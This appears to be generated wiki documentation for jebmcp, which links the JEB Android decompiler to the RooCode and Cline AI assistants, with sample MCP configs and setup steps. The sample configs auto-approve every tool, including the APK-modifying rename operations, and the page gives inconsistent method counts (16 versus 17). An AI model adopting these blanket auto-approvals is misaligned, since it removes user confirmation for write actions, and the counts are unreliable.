Sources: [.roo/mcp.json:11](), [sample_cline_mcp_settings.json:11]()

---

## Disabled Flag

The `disabled` field controls whether the server configuration is active:

```json
"disabled": false
```

| Value | Behavior |
|-------|----------|
| `false` | Server is enabled and will be started when needed |
| `true` | Server configuration is ignored; client will not attempt to connect |

This flag allows temporarily disabling the jebmcp server without removing its configuration.

Sources: [.roo/mcp.json:12](), [sample_cline_mcp_settings.json:12]()

---

## Permission Lists

Client configurations include permission lists that control which MCP tools can be invoked automatically without user confirmation.

### autoApprove List

The `autoApprove` field lists methods that can be called automatically by the client without requiring explicit user permission for each invocation.

**Standard autoApprove Configuration:**

```json
"autoApprove": [
  "ping",
  "check_connection",
  "get_manifest",
  "get_all_exported_activities",
  "get_exported_activities_count",
  "get_an_exported_activity_by_index",
  "get_class_decompiled_code",
  "get_method_decompiled_code",
  "get_method_overrides",
  "get_method_callers",
  "get_superclass",
  "get_interfaces",
  "get_class_methods",
  "get_class_fields",
  "rename_class_name",
  "rename_method_name",
  "rename_field_name"
]
```

**Coverage:** Both RooCode and Cline configurations auto-approve nearly all 16 available methods, including potentially destructive operations like `rename_class_name`.

### alwaysAllow List (RooCode Only)

RooCode includes an additional `alwaysAllow` field with similar contents:

```json
"alwaysAllow": [
  "check_connection",
  "get_class_decompiled_code",
  "get_class_fields",
  "ping",
  "get_manifest",
  "get_all_exported_activities",
  "get_exported_activities_count",
  "get_an_exported_activity_by_index",
  "get_method_decompiled_code",
  "get_method_callers",
  "get_method_overrides",
  "get_superclass",
  "get_interfaces",
  "get_class_methods",
  "rename_class_name",
  "rename_method_name",
  "rename_class_field"
]
```

**Note:** The `alwaysAllow` list contains `"rename_class_field"` instead of `"rename_field_name"` in the RooCode configuration.

**Permission Model Diagram**

```mermaid
graph TB
    subgraph "Client Request Flow"
        USER["User/AI Agent Request"]
        CLIENT["MCP Client Logic"]
        CHECK_AUTO["Check autoApprove list"]
        CHECK_ALLOW["Check alwaysAllow list<br/>(RooCode only)"]
        PROMPT["Prompt user for approval"]
        EXECUTE["Execute MCP tool call"]
    end
    
    USER --> CLIENT
    CLIENT --> CHECK_AUTO
    
    CHECK_AUTO -->|"Method in autoApprove"| EXECUTE
    CHECK_AUTO -->|"Method not in autoApprove"| CHECK_ALLOW
    
    CHECK_ALLOW -->|"Method in alwaysAllow"| EXECUTE
    CHECK_ALLOW -->|"Method not in alwaysAllow"| PROMPT
    
    PROMPT -->|"User approves"| EXECUTE
    PROMPT -->|"User denies"| CANCEL["Cancel request"]
    
    subgraph "Tool Categories"
        READ["Read-only operations<br/>get_*, ping, check_connection"]
        WRITE["Write operations<br/>rename_*"]
    end
    
    EXECUTE -.->|"Most calls are"| READ
    EXECUTE -.->|"Some calls are"| WRITE
```

**Security Implications:**

The permissive default configuration grants automatic approval to all operations, including:

- **Read operations**: Safe queries that retrieve data
- **Write operations**: `rename_class_name`, `rename_method_name`, `rename_field_name` that modify APK metadata

This design assumes a **trusted environment** where the client and user have full authorization to analyze and modify target APK files. For more details, see [Permission Model](#5.4).

Sources: [.roo/mcp.json:13-50](), [sample_cline_mcp_settings.json:13-31]()

---

## Method Name Variations

Different client configurations use slightly different method names for the same operation:

| Operation | RooCode (`autoApprove`) | RooCode (`alwaysAllow`) | Cline |
|-----------|------------------------|------------------------|-------|
| Rename field | `rename_field_name` | `rename_class_field` | `rename_class_field` |

Both variations refer to the same underlying API method. The server accepts both names. This inconsistency exists in the provided sample configurations.

Sources: [.roo/mcp.json:30-49](), [sample_cline_mcp_settings.json:30]()

---

## Complete Configuration Comparison

**RooCode Configuration (`.roo/mcp.json`)**

```mermaid
graph LR
    subgraph "RooCode Config"
        R_CMD["command: 'uv'"]
        R_ARGS["args: jeb-mcp/src/jeb_mcp"]
        R_TIMEOUT["timeout: 1800"]
        R_AUTO["autoApprove: 17 methods"]
        R_ALLOW["alwaysAllow: 17 methods"]
    end
    
    subgraph "Cline Config"
        C_CMD["command: 'uv'"]
        C_ARGS["args: jebmcp/src/jeb_mcp"]
        C_TIMEOUT["timeout: 1800"]
        C_AUTO["autoApprove: 17 methods"]
        C_NO_ALLOW["alwaysAllow: not present"]
    end
    
    subgraph "Shared Features"
        SHARED["Both use uv<br/>Both have 1800s timeout<br/>Both auto-approve all methods"]
    end
    
    R_CMD -.-> SHARED
    C_CMD -.-> SHARED
    
    subgraph "Differences"
        DIFF1["Path: jeb-mcp vs jebmcp"]
        DIFF2["RooCode has alwaysAllow"]
        DIFF3["Method name: rename_field_name vs rename_class_field"]
    end
    
    R_ARGS -.-> DIFF1
    C_ARGS -.-> DIFF1
    R_ALLOW -.-> DIFF2
```

**Key Differences:**

| Feature | RooCode | Cline |
|---------|---------|-------|
| Path format | `jeb-mcp/src/jeb_mcp` | `jebmcp/src/jeb_mcp` |
| `alwaysAllow` field | Present (17 methods) | Not present |
| Field rename method | `rename_field_name` (autoApprove)<br/>`rename_class_field` (alwaysAllow) | `rename_class_field` |

**Shared Features:**

- Both use `uv` as the command
- Both set timeout to 1800 seconds
- Both auto-approve nearly identical method lists
- Both are functionally equivalent despite minor differences

Sources: [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34](), [README.md:32-127]()

---

## Configuration Validation Checklist

Before using a client configuration, verify:

1. **Path correctness**: The `--directory` argument points to the directory containing `server.py`, relative to the config file location
2. **uv installation**: The `uv` command is installed and available in PATH
3. **JEB plugin running**: The MCP.py plugin is loaded in JEB Pro and listening on `localhost:16161`
4. **Permission completeness**: All required methods are listed in `autoApprove` or `alwaysAllow`
5. **Timeout sufficiency**: 1800 seconds is recommended for complex APK analysis

**Validation Flow**

```mermaid
graph TB
    START["Start Validation"]
    
    CHECK_UV["Verify: uv installed<br/>Run: uv --version"]
    CHECK_PATH["Verify: server.py exists<br/>at configured path"]
    CHECK_JEB["Verify: JEB plugin running<br/>curl localhost:16161/mcp"]
    CHECK_PERMS["Verify: Required methods<br/>in autoApprove list"]
    
    START --> CHECK_UV
    CHECK_UV -->|"Success"| CHECK_PATH
    CHECK_UV -->|"Failure"| ERR_UV["Install uv from<br/>docs.astral.sh"]
    
    CHECK_PATH -->|"Success"| CHECK_JEB
    CHECK_PATH -->|"Failure"| ERR_PATH["Fix --directory path<br/>in configuration"]
    
    CHECK_JEB -->|"Success"| CHECK_PERMS
    CHECK_JEB -->|"Failure"| ERR_JEB["Start JEB Pro<br/>Run MCP.py script"]
    
    CHECK_PERMS -->|"Success"| READY["Configuration Ready"]
    CHECK_PERMS -->|"Failure"| ERR_PERMS["Add missing methods<br/>to autoApprove"]
```

Sources: [README.md:8-23]()

---

## Troubleshooting Configuration Issues

Common configuration problems and solutions:

| Problem | Symptom | Solution |
|---------|---------|----------|
| Incorrect path | Server fails to start, "file not found" error | Verify `--directory` path is relative to config file location |
| Missing uv | "command not found: uv" | Install uv from https://docs.astral.sh/uv/ |
| JEB not running | Connection timeout, "Connection refused" | Start JEB Pro and execute MCP.py script |
| Method not approved | Client prompts for permission | Add method name to `autoApprove` list |
| Port conflict | Server starts but cannot connect | Verify nothing else is using port 16161 |

For detailed troubleshooting steps, see [Connection Issues](#8.1).

Sources: [README.md:1-132](), [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34]()

---

# Page: RooCode Configuration

# RooCode Configuration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.roo/mcp.json](.roo/mcp.json)
- [README.md](README.md)

</details>



This document provides detailed instructions for configuring the RooCode VS Code extension to connect to the jebmcp system. RooCode is an AI-powered coding assistant that uses the Model Context Protocol (MCP) to communicate with external tools.

**Scope**: This page covers RooCode-specific configuration in `.roo/mcp.json`. For Cline configuration, see [5.2](#5.2). For detailed schema reference, see [5.3](#5.3). For permission model details, see [5.4](#5.4).

Sources: [README.md:32-127](), [.roo/mcp.json:1-53]()

## Prerequisites

Before configuring RooCode, ensure the following components are installed and operational:

| Component | Requirement | Purpose |
|-----------|-------------|---------|
| VS Code | Latest version | IDE hosting RooCode extension |
| RooCode Extension | Installed from marketplace | MCP client interface |
| Python | ≥ 3.11 | FastMCP server runtime |
| uv | Latest version | Package manager and runner |
| JEB Pro | Running with MCP.py plugin | Backend analysis engine |

The JEB Pro MCP.py plugin must be running and listening on `http://127.0.0.1:16161` before RooCode can successfully connect. See [2.1](#2.1) for JEB plugin installation instructions.

Sources: [README.md:10-23]()

## Configuration File Structure

RooCode reads its MCP server configuration from `.roo/mcp.json` in the project root directory. This file is created automatically when you initialize RooCode's MCP settings in VS Code.

**Directory Structure**:
```
project-root/
├── .roo/
│   └── mcp.json          # RooCode MCP configuration
├── jeb-mcp/
│   └── src/
│       └── jeb_mcp/
│           ├── server.py           # FastMCP server entry point
│           ├── server_generated.py # Tool definitions
│           └── MCP.py              # JEB plugin
└── README.md
```

Sources: [README.md:34-48]()

### Configuration Architecture

```mermaid
graph TB
    subgraph "VS Code Instance"
        ROOCODE["RooCode Extension"]
        CONFIG[".roo/mcp.json"]
        WORKSPACE["Project Workspace"]
    end
    
    subgraph "Configuration Fields"
        CMD["command: 'uv'"]
        ARGS["args: ['--directory', 'jeb-mcp/src/jeb_mcp', 'run', 'server.py']"]
        TIMEOUT["timeout: 1800"]
        DISABLED["disabled: false"]
        AUTOAPPROVE["autoApprove: [16 methods]"]
        ALWAYSALLOW["alwaysAllow: [17 methods]"]
    end
    
    subgraph "Runtime Behavior"
        PROCESS["uv process spawned"]
        FASTMCP["FastMCP server.py"]
        STDIO["stdio transport"]
        PERMISSIONS["Permission checks"]
    end
    
    ROOCODE -->|reads| CONFIG
    CONFIG -->|maps to| WORKSPACE
    
    CONFIG --> CMD
    CONFIG --> ARGS
    CONFIG --> TIMEOUT
    CONFIG --> DISABLED
    CONFIG --> AUTOAPPROVE
    CONFIG --> ALWAYSALLOW
    
    CMD --> PROCESS
    ARGS --> PROCESS
    PROCESS --> FASTMCP
    FASTMCP --> STDIO
    ROOCODE <-->|MCP protocol| STDIO
    
    AUTOAPPROVE --> PERMISSIONS
    ALWAYSALLOW --> PERMISSIONS
    PERMISSIONS --> FASTMCP
    
    TIMEOUT -.->|kills after 1800s| PROCESS
    DISABLED -.->|prevents| PROCESS
```

This diagram shows how `.roo/mcp.json` configuration fields map to runtime behavior. The `command` and `args` fields launch the FastMCP `server.py` process, while `autoApprove` and `alwaysAllow` control which methods can be called without user confirmation.

Sources: [.roo/mcp.json:1-53](), [README.md:55-106]()

## Configuration Schema

The `.roo/mcp.json` file follows this structure:

```json
{
  "mcpServers": {
    "jeb": {
      "command": "uv",
      "args": ["--directory", "jeb-mcp/src/jeb_mcp", "run", "server.py"],
      "timeout": 1800,
      "disabled": false,
      "autoApprove": [...],
      "alwaysAllow": [...]
    }
  }
}
```

### Configuration Fields

| Field | Type | Required | Description |
|-------|------|----------|-------------|
| `mcpServers` | Object | Yes | Top-level container for all MCP server configurations |
| `jeb` | Object | Yes | Server identifier (can be any name) |
| `command` | String | Yes | Executable to launch: `"uv"` |
| `args` | Array[String] | Yes | Command arguments to pass to `uv` |
| `timeout` | Number | No | Maximum server lifetime in seconds (default: 1800) |
| `disabled` | Boolean | No | If `true`, prevents server from starting (default: false) |
| `autoApprove` | Array[String] | No | Methods that skip user confirmation dialogs |
| `alwaysAllow` | Array[String] | No | Methods that skip all permission checks |

**Command Arguments Breakdown**:

The `args` array `["--directory", "jeb-mcp/src/jeb_mcp", "run", "server.py"]` translates to:

```bash
uv --directory jeb-mcp/src/jeb_mcp run server.py
```

- `--directory jeb-mcp/src/jeb_mcp`: Sets working directory to where `pyproject.toml` and `server.py` are located
- `run`: uv command to execute a script in the project environment
- `server.py`: FastMCP server entry point

Sources: [.roo/mcp.json:1-53](), [README.md:55-106]()

## Permission Configuration

The RooCode configuration includes two permission lists that control method access:

### autoApprove Methods

The `autoApprove` list (16 methods) allows these operations to execute without showing a confirmation dialog:

```json
"autoApprove": [
  "ping",
  "check_connection",
  "get_manifest",
  "get_all_exported_activities",
  "get_exported_activities_count",
  "get_an_exported_activity_by_index",
  "get_class_decompiled_code",
  "get_method_decompiled_code",
  "get_method_overrides",
  "get_method_callers",
  "get_superclass",
  "get_interfaces",
  "get_class_methods",
  "get_class_fields",
  "rename_class_name",
  "rename_method_name",
  "rename_field_name"
]
```

### alwaysAllow Methods

The `alwaysAllow` list (17 methods) bypasses all permission checks entirely:

```json
"alwaysAllow": [
  "check_connection",
  "get_class_decompiled_code",
  "get_class_fields",
  "ping",
  "get_manifest",
  "get_all_exported_activities",
  "get_exported_activities_count",
  "get_an_exported_activity_by_index",
  "get_method_decompiled_code",
  "get_method_callers",
  "get_method_overrides",
  "get_superclass",
  "get_interfaces",
  "get_class_methods",
  "rename_class_name",
  "rename_method_name",
  "rename_class_field"
]
```

**Key Observations**:
- Both lists include **destructive operations** (`rename_*` methods)
- The lists are nearly identical (only `rename_field_name` vs `rename_class_field` differs)
- This permissive configuration assumes a **trusted environment** where the AI assistant has full access to analysis and modification operations

For detailed permission model explanation, see [5.4](#5.4).

Sources: [.roo/mcp.json:13-50](), [README.md:65-102]()

### Permission Flow Diagram

```mermaid
sequenceDiagram
    participant USER as "User/AI Agent"
    participant ROOCODE as "RooCode Extension"
    participant CONFIG as ".roo/mcp.json"
    participant FASTMCP as "server.py"
    
    USER->>ROOCODE: "Request: get_method_decompiled_code()"
    ROOCODE->>CONFIG: "Check autoApprove list"
    
    alt Method in autoApprove
        CONFIG-->>ROOCODE: "Found in autoApprove"
        ROOCODE->>FASTMCP: "Execute without dialog"
    else Method NOT in autoApprove
        CONFIG-->>ROOCODE: "Not in autoApprove"
        ROOCODE->>USER: "Show confirmation dialog"
        USER->>ROOCODE: "User approves/denies"
        alt User approved
            ROOCODE->>FASTMCP: "Execute"
        else User denied
            ROOCODE-->>USER: "Request blocked"
        end
    end
    
    ROOCODE->>CONFIG: "Check alwaysAllow list"
    alt Method in alwaysAllow
        CONFIG-->>ROOCODE: "Found in alwaysAllow"
        Note over ROOCODE: "Skip ALL permission checks"
        ROOCODE->>FASTMCP: "Execute immediately"
    end
    
    FASTMCP-->>ROOCODE: "Return result"
    ROOCODE-->>USER: "Display result"
```

This diagram illustrates how RooCode checks permission lists before executing methods. Methods in `alwaysAllow` bypass all checks, while `autoApprove` skips confirmation dialogs but may still trigger other security mechanisms.

Sources: [.roo/mcp.json:13-50]()

## Step-by-Step Setup

Follow these steps to configure RooCode for jebmcp:

### Step 1: Open Project in VS Code

Open the jebmcp repository root directory in VS Code. The directory structure should match:

```
project-root/
├── .roo/              # Created in Step 2
├── jeb-mcp/
│   ├── pyproject.toml
│   ├── src/
│   │   └── jeb_mcp/
│   │       ├── MCP.py
│   │       ├── server.py
│   │       └── server_generated.py
│   └── uv.lock
└── sample_cline_mcp_settings.json
```

Sources: [README.md:34-48]()

### Step 2: Initialize RooCode MCP Configuration

1. Click the **RooCode icon** in the VS Code activity bar (left sidebar)
2. In the RooCode chat panel, click the **`...` menu** (top-right corner)
3. Select **"Edit Project MCP"** or equivalent option
4. This creates `.roo/mcp.json` in the project root

Sources: [README.md:50-51]()

### Step 3: Edit `.roo/mcp.json`

Replace the contents of `.roo/mcp.json` with the following configuration:

```json
{
  "mcpServers": {
    "jeb": {
      "command": "uv",
      "args": [
        "--directory",
        "jeb-mcp/src/jeb_mcp",
        "run",
        "server.py"
      ],
      "timeout": 1800,
      "disabled": false,
      "autoApprove": [
        "ping",
        "check_connection",
        "get_manifest",
        "get_all_exported_activities",
        "get_exported_activities_count",
        "get_an_exported_activity_by_index",
        "get_class_decompiled_code",
        "get_method_decompiled_code",
        "get_method_overrides",
        "get_method_callers",
        "get_superclass",
        "get_interfaces",
        "get_class_methods",
        "get_class_fields",
        "rename_class_name",
        "rename_method_name",
        "rename_field_name"
      ],
      "alwaysAllow": [
        "check_connection",
        "get_class_decompiled_code",
        "get_class_fields",
        "ping",
        "get_manifest",
        "get_all_exported_activities",
        "get_exported_activities_count",
        "get_an_exported_activity_by_index",
        "get_method_decompiled_code",
        "get_method_callers",
        "get_method_overrides",
        "get_superclass",
        "get_interfaces",
        "get_class_methods",
        "rename_class_name",
        "rename_method_name",
        "rename_class_field"
      ]
    }
  }
}
```

After saving, RooCode should automatically detect the jeb MCP server in its server list.

Sources: [.roo/mcp.json:1-53](), [README.md:55-108]()

### Step 4: Start JEB Pro Plugin

Before using RooCode, start the JEB plugin:

1. Open JEB Pro application
2. Navigate to **File → Scripts → Scripts selector...**
3. Select `jeb-mcp/src/jeb_mcp/MCP.py`
4. Execute the script

Verify the following output appears in JEB's Logger window:

```
[MCP] Plugin loaded
[MCP] Plugin running
[MCP] Server started at http://127.0.0.1:16161
```

The JSON-RPC server on `localhost:16161` must be running before RooCode can connect.

Sources: [README.md:110-117]()

### Step 5: Verify Connection

In the RooCode chat panel, test the connection:

```
Connect to MCP JEB
```

RooCode should respond confirming the connection. You can also explicitly test with:

```
Use check_connection to verify JEB is running
```

Sources: [README.md:119-126]()

## Example Workflow

The following example demonstrates a complete RooCode workflow for analyzing and refactoring an Android APK:

### Multi-Step Analysis Task

```
1. Connect to MCP JEB
2. Analyze the Lnet/xxx/MainActivity; class in D:\xxx.apk
3. Rename all methods with names shorter than 3 characters based on their functionality
4. If the methods call other classes, analyze those classes and rename methods with names shorter than 3 characters
5. Output the analysis process
```

This workflow exercises multiple jebmcp capabilities:

| Step | Operations Used | Purpose |
|------|-----------------|---------|
| 1 | `check_connection` | Verify JEB plugin is running |
| 2 | `get_class_decompiled_code` | Retrieve class source code |
| 2 | `get_class_methods` | List all methods in the class |
| 3 | `get_method_decompiled_code` | Analyze individual method implementations |
| 3 | `rename_method_name` | Refactor based on semantic understanding |
| 4 | `get_method_callers` | Identify cross-references |
| 4 | `get_class_decompiled_code` | Recursively analyze called classes |
| 4 | `rename_method_name` | Continue refactoring in related classes |

Sources: [README.md:119-126]()

### Workflow Execution Diagram

```mermaid
graph TB
    START["User: 'Connect to MCP JEB'"]
    
    START --> CONNECT["RooCode calls<br/>check_connection"]
    CONNECT --> VERIFY["server.py → MCP.py<br/>JSON-RPC ping"]
    VERIFY --> ANALYZE["User: 'Analyze MainActivity'"]
    
    ANALYZE --> GET_CLASS["RooCode calls<br/>get_class_decompiled_code"]
    GET_CLASS --> PARSE["AI parses decompiled code"]
    
    PARSE --> LIST_METHODS["RooCode calls<br/>get_class_methods"]
    LIST_METHODS --> FILTER["Filter methods with<br/>name.length < 3"]
    
    FILTER --> LOOP_START{"For each<br/>short method"}
    LOOP_START -->|Yes| GET_METHOD["get_method_decompiled_code"]
    GET_METHOD --> UNDERSTAND["AI understands functionality"]
    UNDERSTAND --> RENAME["rename_method_name<br/>with semantic name"]
    RENAME --> CHECK_CALLS["get_method_callers<br/>find cross-references"]
    CHECK_CALLS --> LOOP_START
    
    LOOP_START -->|No more| RECURSE{"Called classes<br/>need analysis?"}
    RECURSE -->|Yes| ANALYZE
    RECURSE -->|No| OUTPUT["Output analysis summary"]
    OUTPUT --> END["Task complete"]
```

This diagram shows how RooCode orchestrates multiple jebmcp API calls to accomplish a complex refactoring task. The AI agent autonomously decides which methods to call based on the analysis state.

Sources: [README.md:119-126]()

## Configuration Best Practices

### Timeout Setting

The default timeout of `1800` seconds (30 minutes) is appropriate for large APK analysis tasks:

- **Decompilation** of complex methods can take 10-60 seconds per method
- **Recursive analysis** across multiple classes accumulates time
- **Network latency** between FastMCP server and JEB plugin adds overhead

For smaller APKs or simpler tasks, you can reduce the timeout:

```json
"timeout": 600  // 10 minutes for quick analyses
```

### Disabling the Server

To temporarily disable the jeb MCP server without removing the configuration:

```json
"disabled": true
```

This prevents RooCode from launching `server.py` when the extension starts.

### Custom Server Names

You can define multiple MCP server configurations by using different keys:

```json
{
  "mcpServers": {
    "jeb-production": {
      "command": "uv",
      "args": ["--directory", "jeb-mcp/src/jeb_mcp", "run", "server.py"],
      ...
    },
    "jeb-development": {
      "command": "uv",
      "args": ["--directory", "jeb-mcp-dev/src/jeb_mcp", "run", "server.py"],
      ...
    }
  }
}
```

RooCode will list both servers, allowing you to switch between environments.

Sources: [.roo/mcp.json:1-53]()

## Troubleshooting

### Server Not Appearing in RooCode

**Symptom**: The "jeb" server does not appear in RooCode's MCP server list.

**Solutions**:
1. Verify `.roo/mcp.json` is in the project root directory opened in VS Code
2. Check JSON syntax is valid (no trailing commas, proper quotes)
3. Reload VS Code window: `Ctrl+Shift+P` → "Developer: Reload Window"
4. Check VS Code's Output panel for RooCode extension errors

### Connection Failed

**Symptom**: RooCode shows "Failed to connect to jeb server" or timeout errors.

**Solutions**:
1. Verify JEB Pro is running with MCP.py plugin active
2. Check JEB Logger shows `[MCP] Server started at http://127.0.0.1:16161`
3. Test JSON-RPC server manually:
   ```bash
   curl -X POST http://127.0.0.1:16161/mcp \
     -H "Content-Type: application/json" \
     -d '{"jsonrpc":"2.0","method":"ping","params":[],"id":1}'
   ```
4. Verify no firewall blocking `localhost:16161`

For comprehensive troubleshooting, see [8.1](#8.1).

### Permission Denied Errors

**Symptom**: RooCode shows permission dialogs for methods that should be auto-approved.

**Solutions**:
1. Verify method names in `autoApprove` match exactly (case-sensitive)
2. Check for typos: `rename_field_name` vs `rename_class_field` inconsistency
3. Add missing methods to the `autoApprove` or `alwaysAllow` list
4. Restart RooCode after modifying `.roo/mcp.json`

Sources: [.roo/mcp.json:1-53](), [README.md:110-117]()

## Related Pages

- [5.2 Cline Configuration](#5.2): Configure Cline AI assistant
- [5.3 Configuration Schema Reference](#5.3): Detailed schema documentation
- [5.4 Permission Model](#5.4): Security implications of `autoApprove` and `alwaysAllow`
- [3.3 Running the Server](#3.3): Manual server startup without client tools
- [8.1 Connection Issues](#8.1): Advanced troubleshooting for connection problems

---

# Page: Cline Configuration

# Cline Configuration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [sample_cline_mcp_settings.json](sample_cline_mcp_settings.json)

</details>



This page documents how to configure Cline AI Assistant to connect to the jebmcp system for Android APK analysis. For RooCode configuration, see [RooCode Configuration](#5.1). For detailed information about configuration schema fields, see [Configuration Schema Reference](#5.3).

## Overview

Cline is an AI-powered coding assistant that runs in Visual Studio Code. The jebmcp system provides a sample configuration file that enables Cline to communicate with the JEB Pro decompiler through the FastMCP server. Unlike RooCode which stores configuration in `.roo/mcp.json`, Cline uses its own MCP settings file, typically located in the VS Code settings or workspace configuration.

**Sources:** [README.md:1-6](), [sample_cline_mcp_settings.json:1-34]()

## Configuration File Location

The sample configuration is provided in the repository root as `sample_cline_mcp_settings.json`. Users need to integrate this configuration into their Cline settings, which varies depending on whether using workspace-specific or global Cline settings.

```mermaid
graph TB
    REPO["jebmcp Repository"]
    SAMPLE["sample_cline_mcp_settings.json"]
    CLINE_GLOBAL["Cline Global Settings<br/>(VS Code User Settings)"]
    CLINE_WORKSPACE["Cline Workspace Settings<br/>(Workspace .vscode folder)"]
    
    REPO --> SAMPLE
    SAMPLE -.->|"Copy configuration to"| CLINE_GLOBAL
    SAMPLE -.->|"Copy configuration to"| CLINE_WORKSPACE
    
    CLINE_GLOBAL --> CLINE_RUNTIME["Cline Runtime<br/>MCP Server Connection"]
    CLINE_WORKSPACE --> CLINE_RUNTIME
```

**Diagram: Configuration File Integration Path**

**Sources:** [sample_cline_mcp_settings.json:1-34]()

## Configuration Structure

The sample configuration file defines a single MCP server named `jeb` with all necessary parameters for launching and connecting to the FastMCP server.

### Complete Configuration Example

```json
{
    "mcpServers": {
      "jeb": {
        "command": "uv",
        "args": [
          "--directory",
          "jebmcp/src/jeb_mcp",
          "run",
          "server.py"
        ],
        "timeout": 1800,
        "disabled": false,
        "autoApprove": [
          "ping",
          "check_connection",
          "get_manifest",
          "get_all_exported_activities",
          "get_exported_activities_count",
          "get_an_exported_activity_by_index",
          "get_class_decompiled_code",
          "get_method_decompiled_code",
          "get_method_overrides",
          "get_method_callers",
          "get_superclass",
          "get_interfaces",
          "get_class_methods",
          "get_class_fields",
          "rename_class_name",
          "rename_method_name",
          "rename_class_field"
        ]
      }
    }
}
```

**Sources:** [sample_cline_mcp_settings.json:1-34]()

## Configuration Fields

### Server Identification

| Field | Value | Description |
|-------|-------|-------------|
| `mcpServers.jeb` | Object | Server configuration block identified as "jeb" |

The `jeb` identifier is arbitrary and can be changed, but must be consistent when referencing the server in Cline conversations.

**Sources:** [sample_cline_mcp_settings.json:2-3]()

### Launch Parameters

```mermaid
graph LR
    COMMAND["command: 'uv'"]
    ARGS["args array"]
    ARG1["--directory"]
    ARG2["jebmcp/src/jeb_mcp"]
    ARG3["run"]
    ARG4["server.py"]
    
    COMMAND --> LAUNCH["Launch Command"]
    ARGS --> ARG1
    ARG1 --> ARG2
    ARG2 --> ARG3
    ARG3 --> ARG4
    ARG4 --> LAUNCH
    
    LAUNCH --> PROCESS["FastMCP Server Process<br/>stdio transport"]
```

**Diagram: Launch Command Construction**

| Field | Value | Description |
|-------|-------|-------------|
| `command` | `"uv"` | The uv package manager executable |
| `args[0]` | `"--directory"` | Specifies working directory for uv |
| `args[1]` | `"jebmcp/src/jeb_mcp"` | Path to FastMCP server directory |
| `args[2]` | `"run"` | uv subcommand to execute Python |
| `args[3]` | `"server.py"` | FastMCP server entry point |

**Important:** The directory path uses `jebmcp/src/jeb_mcp` (no hyphen in "jebmcp"). This differs from the RooCode configuration which uses `jeb-mcp/src/jeb_mcp` (with hyphen). The path must be adjusted based on your local repository directory name.

**Sources:** [sample_cline_mcp_settings.json:4-10]()

### Operational Parameters

| Field | Value | Purpose |
|-------|-------|---------|
| `timeout` | `1800` | Maximum server idle time in seconds (30 minutes) |
| `disabled` | `false` | Server enabled by default |

The 1800-second timeout accommodates long-running APK analysis operations, particularly for large applications or complex decompilation tasks.

**Sources:** [sample_cline_mcp_settings.json:11-12]()

### Permission Lists

The `autoApprove` array contains 17 methods that Cline will automatically approve without user confirmation. This list includes all available jebmcp methods.

```mermaid
graph TB
    subgraph "autoApprove Methods (17 total)"
        CONNECTIVITY["Connectivity<br/>• ping<br/>• check_connection"]
        MANIFEST["Manifest Analysis<br/>• get_manifest"]
        ACTIVITIES["Activity Analysis<br/>• get_all_exported_activities<br/>• get_exported_activities_count<br/>• get_an_exported_activity_by_index"]
        DECOMPILATION["Decompilation<br/>• get_class_decompiled_code<br/>• get_method_decompiled_code"]
        ANALYSIS["Code Analysis<br/>• get_method_overrides<br/>• get_method_callers<br/>• get_superclass<br/>• get_interfaces"]
        INTROSPECTION["Class Introspection<br/>• get_class_methods<br/>• get_class_fields"]
        REFACTORING["Refactoring<br/>• rename_class_name<br/>• rename_method_name<br/>• rename_class_field"]
    end
```

**Diagram: Auto-Approved Method Categories**

**Sources:** [sample_cline_mcp_settings.json:13-31]()

## Key Differences from RooCode Configuration

The Cline configuration differs from RooCode's `.roo/mcp.json` in several ways:

| Aspect | Cline | RooCode |
|--------|-------|---------|
| **Configuration File** | `sample_cline_mcp_settings.json` | `.roo/mcp.json` |
| **Directory Path** | `jebmcp/src/jeb_mcp` | `jeb-mcp/src/jeb_mcp` |
| **Permission Lists** | Only `autoApprove` | Both `autoApprove` and `alwaysAllow` |
| **Field Name Variant** | `rename_class_field` | `rename_field_name` |
| **Total autoApprove** | 17 methods | 17 methods |

The absence of `alwaysAllow` in the Cline configuration means Cline relies solely on `autoApprove` for permission management. See [Permission Model](#5.4) for details on the distinction between these lists.

**Sources:** [sample_cline_mcp_settings.json:13-31](), [README.md:65-103]()

## Setup Process

```mermaid
sequenceDiagram
    participant User
    participant VSCode as "VS Code"
    participant Cline as "Cline Extension"
    participant Config as "MCP Settings"
    participant UV as "uv Package Manager"
    participant FastMCP as "FastMCP Server"
    participant JEB as "JEB Plugin"
    
    User->>VSCode: Open jebmcp repository
    User->>JEB: Start MCP.py plugin
    JEB-->>JEB: JSON-RPC server on localhost:16161
    
    User->>Cline: Access Cline settings
    User->>Config: Add sample_cline_mcp_settings.json content
    Config-->>Cline: Configuration loaded
    
    User->>Cline: Start conversation/task
    Cline->>UV: Launch: uv --directory jebmcp/src/jeb_mcp run server.py
    UV->>FastMCP: Start server.py with stdio transport
    FastMCP-->>Cline: MCP server ready
    
    Cline->>FastMCP: Call MCP tool (e.g., get_manifest)
    FastMCP->>JEB: HTTP POST JSON-RPC request
    JEB->>JEB: Process request using JEB APIs
    JEB-->>FastMCP: JSON-RPC response
    FastMCP-->>Cline: MCP response
    Cline-->>User: Display result
```

**Diagram: Cline Configuration and Connection Flow**

### Step-by-Step Instructions

1. **Ensure Prerequisites:**
   - Python 3.11 or higher installed
   - uv package manager installed
   - JEB Pro with MCP.py plugin running
   - Cline extension installed in VS Code

2. **Copy Configuration:**
   - Locate `sample_cline_mcp_settings.json` in repository root
   - Open Cline extension settings in VS Code
   - Add or merge the configuration into Cline's MCP servers section

3. **Adjust Directory Path:**
   - Verify the `args[1]` path matches your local repository structure
   - If repository is cloned as `jeb-mcp`, use `jeb-mcp/src/jeb_mcp`
   - If repository is named differently, adjust accordingly

4. **Verify JEB Plugin:**
   - Confirm JEB Pro shows: `[MCP] Server started at http://127.0.0.1:16161`
   - Use `check_connection` tool in Cline to verify connectivity

**Sources:** [README.md:8-23](), [sample_cline_mcp_settings.json:1-34]()

## Path Resolution

The `args[1]` directory path is relative to the workspace root opened in VS Code. The path resolution works as follows:

```mermaid
graph TB
    VSCODE_ROOT["VS Code Workspace Root"]
    JEBMCP_DIR["jebmcp/<br/>(or jeb-mcp/)"]
    SRC_DIR["src/"]
    JEB_MCP_DIR["jeb_mcp/"]
    SERVER_PY["server.py"]
    
    VSCODE_ROOT --> JEBMCP_DIR
    JEBMCP_DIR --> SRC_DIR
    SRC_DIR --> JEB_MCP_DIR
    JEB_MCP_DIR --> SERVER_PY
    
